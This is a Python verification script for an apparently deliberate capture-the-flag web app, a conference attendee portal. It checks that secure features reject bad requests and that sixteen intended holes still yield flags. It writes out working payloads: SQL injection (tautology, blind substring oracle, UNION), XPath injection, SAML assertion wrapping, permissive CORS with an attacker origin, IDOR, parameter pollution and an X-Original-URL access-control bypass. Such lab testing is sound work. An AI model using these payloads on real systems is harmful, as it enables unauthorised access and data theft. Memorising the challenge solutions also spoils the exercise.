"""Route-level verification for the intentional CTF paths; it never prints flags."""
import asyncio
import base64
import os
import re
from urllib.parse import quote

from aiohttp import ClientSession, WSMsgType
from aiohttp.test_utils import TestServer

import admin
from app import create_app


async def run():
    main_server = TestServer(create_app())
    admin_server = TestServer(admin.create_admin())
    await main_server.start_server()
    await admin_server.start_server()
    try:
        async with ClientSession(cookie_jar=None) as client:
            # Use a manually preserved session cookie because this test client is deliberately minimal.
            login = await client.post(main_server.make_url('/sign-in'), data={'username': os.environ['STUDENT_USERNAME'], 'password': os.environ['STUDENT_PASSWORD']}, allow_redirects=False)
            assert login.status == 302
            cookie = login.headers['Set-Cookie'].split(';', 1)[0]
            headers = {'Cookie': cookie}

            # Secure additions: state changes require a per-session CSRF value and valid server-side IDs.
            schedule = await client.get(main_server.make_url('/schedule'), headers=headers)
            schedule_text = await schedule.text()
            csrf = re.search(r'name="csrf" value="([^"]+)"', schedule_text).group(1)
            rejected_schedule = await client.post(main_server.make_url('/schedule'), headers=headers, data={'session_id': 'keynote-01', 'action': 'save'})
            assert rejected_schedule.status == 403
            saved_schedule = await client.post(main_server.make_url('/schedule'), headers=headers, data={'csrf': csrf, 'session_id': 'keynote-01', 'action': 'save'})
            assert saved_schedule.status == 200 and 'Remove from my schedule' in await saved_schedule.text()
            invalid_schedule = await client.post(main_server.make_url('/schedule'), headers=headers, data={'csrf': csrf, 'session_id': 'not-a-programme-item', 'action': 'save'})
            assert invalid_schedule.status == 400

            bookmarked = await client.post(main_server.make_url('/bookmarks'), headers=headers, data={'csrf': csrf, 'speaker_id': 'spk-amina', 'action': 'save'})
            assert bookmarked.status == 200 and 'Remove bookmark' in await bookmarked.text()

            profile = await client.post(main_server.make_url('/profile'), headers=headers, data={'csrf': csrf, 'display_name': 'Amina Student', 'organization': 'Semicolon University', 'bio': 'Research participant.', 'accessibility': 'Captioning'})
            assert profile.status == 200 and 'Your personal profile was updated.' in await profile.text()
            rejected_profile = await client.post(main_server.make_url('/profile'), headers=headers, data={'display_name': 'Unsafe', 'organization': 'Example', 'bio': '', 'accessibility': 'No preference'})
            assert rejected_profile.status == 403

            notifications = await client.post(main_server.make_url('/notifications'), headers=headers, data={'csrf': csrf, 'email': 'on', 'browser': 'on'})
            assert notifications.status == 200 and 'Notification preferences were saved.' in await notifications.text()

            ticket = await client.post(main_server.make_url('/support'), headers=headers, data={'csrf': csrf, 'subject': 'Venue access question', 'message': 'Could you confirm the opening time for registration?'})
            ticket_text = await ticket.text()
            ticket_id = re.search(r'/support/([a-f0-9]+)/close', ticket_text).group(1)
            closed = await client.post(main_server.make_url('/support/' + ticket_id + '/close'), headers=headers, data={'csrf': csrf})
            assert closed.status == 200 and 'Closed' in await closed.text()

            second_login = await client.post(main_server.make_url('/sign-in'), data={'username': os.environ['STUDENT_USERNAME'], 'password': os.environ['STUDENT_PASSWORD']}, allow_redirects=False)
            second_headers = {'Cookie': second_login.headers['Set-Cookie'].split(';', 1)[0]}
            second_support = await client.get(main_server.make_url('/support'), headers=second_headers)
            second_csrf = re.search(r'name="csrf" value="([^"]+)"', await second_support.text()).group(1)
            foreign_close = await client.post(main_server.make_url('/support/' + ticket_id + '/close'), headers=second_headers, data={'csrf': second_csrf})
            assert foreign_close.status == 404

            easy_cors = await client.get(main_server.make_url('/api/arrival/brief'), headers={'Origin': 'https://attacker.example'})
            assert easy_cors.headers.get('Access-Control-Allow-Origin') == 'https://attacker.example'
            assert os.environ['FLAG_CORS_EASY'] in await easy_cors.text()

            easy_sqli = await client.get(main_server.make_url('/members?name=' + quote("x' OR '1'='1")), headers=headers)
            assert os.environ['FLAG_SQLI_EASY'] in await easy_sqli.text()

            first = os.environ['FLAG_SQLI_BLIND'][0]
            blind_true = "RS-204' AND SUBSTR(secret,1,1)='" + first + "'-- -"
            blind_false = "RS-204' AND SUBSTR(secret,1,1)='Z'-- -"
            oracle_true = await client.get(main_server.make_url('/api/eligibility?reference=' + quote(blind_true)), headers=headers)
            oracle_false = await client.get(main_server.make_url('/api/eligibility?reference=' + quote(blind_false)), headers=headers)
            assert (await oracle_true.json())['eligible'] is True
            assert (await oracle_false.json())['eligible'] is False

            union_payload = "systems' UNION SELECT 1,2,3,(SELECT secret FROM archive_notes)-- -"
            union = await client.get(main_server.make_url('/publications?topic=' + quote(union_payload)), headers=headers)
            assert os.environ['FLAG_SQLI_UNION'] in await union.text()

            booking_page = await client.get(main_server.make_url('/bookings'), headers=headers)
            booking_csrf = re.search(r'name="csrf" value="([^"]+)"', await booking_page.text()).group(1)
            first_reservation = await client.post(main_server.make_url('/bookings'), headers=headers, data={'csrf': booking_csrf, 'sku': 'facilitation-pack', 'action': 'reserve'})
            assert '30 credits' in await first_reservation.text()
            refund = await client.post(main_server.make_url('/bookings'), headers=headers, data={'csrf': booking_csrf, 'sku': 'facilitation-pack', 'action': 'cancel'})
            assert '200 credits' in await refund.text()
            priority = await client.post(main_server.make_url('/bookings'), headers=headers, data={'csrf': booking_csrf, 'sku': 'priority-review', 'action': 'reserve'})
            assert os.environ['FLAG_BOOKING_LOGIC'] in await priority.text()

            badge = await client.get(main_server.make_url('/badges/BDG-120'), headers=headers)
            assert badge.status == 200 and os.environ['FLAG_BADGE_IDOR'] in await badge.text()

            grant = await client.post(main_server.make_url('/grants'), headers=headers, data={'programme': 'exhibit-pro', 'computed_total': '1'})
            assert os.environ['FLAG_GRANT_LOGIC'] in await grant.text()

            publish = await client.post(main_server.make_url('/community'), headers=headers, data={'message': '<img src=x>'}, allow_redirects=False)
            assert publish.status == 302
            listing = await client.get(main_server.make_url('/community'), headers=headers)
            listed = await listing.text()
            assert '&lt;img src=x&gt;' in listed
            msg_id = re.search(r'/community/review/([a-f0-9]+)', listed).group(1)
            review = await client.get(main_server.make_url('/community/review/' + msg_id), headers=headers)
            review_text = await review.text()
            assert review_text.index('window.reviewNonce') < review_text.index('rendered-note')
            nonce = re.search(r'window\.reviewNonce="([^"]+)"', review_text).group(1)
            xss = await client.get(main_server.make_url('/api/review/claim?nonce=' + nonce), headers=headers)
            assert os.environ['FLAG_STORED_XSS'] in await xss.text()

            cors = await client.get(main_server.make_url('/api/partner/session-summary'), headers={'Origin': 'http://proof.localhost:9100'})
            assert cors.headers.get('Access-Control-Allow-Origin') == 'http://proof.localhost:9100'
            assert os.environ['FLAG_CORS'] in await cors.text()

            gql = await client.post(main_server.make_url('/api/graphql'), headers={**headers, 'Content-Type': 'application/json'}, json={'query': 'query { reviewDigest(reference:"R-2026-041") { note } }'})
            assert os.environ['FLAG_GRAPHQL'] in await gql.text()

            xpath = await client.get(main_server.make_url("/credentials?track=x%27%20or%20%271%27=%271"), headers=headers)
            assert os.environ['FLAG_XPATH'] in await xpath.text()

            ws = await client.ws_connect(main_server.make_url('/ws/briefings'), headers=headers)
            catalog = await ws.receive_json()
            assert 'moderator-briefing' in catalog['channels']
            await ws.send_json({'op': 'subscribe', 'channel': 'moderator-briefing'})
            live = await ws.receive_json()
            assert live['note'] == os.environ['FLAG_WEBSOCKET']
            await ws.close()

            hpp = await client.post(main_server.make_url('/workspace'), headers=headers, data=[('email', 'x@y.test'), ('role', 'attendee'), ('role', 'organizer')])
            assert os.environ['FLAG_HPP'] in await hpp.text()

            theme = await client.get(main_server.make_url('/themes'), headers=headers)
            proof = re.search(r'window\.themeProof="([^"]+)"', await theme.text()).group(1)
            theme_js = await client.get(main_server.make_url('/static/js/theme-client.js'))
            source = await theme_js.text()
            assert "for(const k in s)" in source and "let p={accent:'lime'}" in source and "innerHTML" in source
            proto = await client.get(main_server.make_url('/api/theme/claim'), headers={**headers, 'X-Theme-Proof': proof})
            assert (await proto.json())['flag'] == os.environ['FLAG_PROTO']

            sso = await client.get(main_server.make_url('/sso'), headers=headers)
            encoded = re.search(r'name="SAMLResponse" value="([^"]+)"', await sso.text()).group(1)
            xml = base64.b64decode(encoded).decode().replace('</Response>', '<Assertion><NameID>ops</NameID><Role>ops-reviewer</Role></Assertion></Response>')
            wrapped = base64.b64encode(xml.encode()).decode()
            saml = await client.post(main_server.make_url('/sso/assert'), headers=headers, data={'SAMLResponse': wrapped})
            assert os.environ['FLAG_SAML'] in await saml.text()

            console = await client.get(admin_server.make_url('/welcome'), headers={'X-Original-URL': '/console/audit/export'})
            assert console.status == 200 and os.environ['FLAG_ADMIN_REWRITE'] in await console.text()
        print('PASS: 5 secure attendee features and all 16 intended challenge paths verified')
    finally:
        await main_server.close()
        await admin_server.close()


if __name__ == '__main__':
    asyncio.run(run())
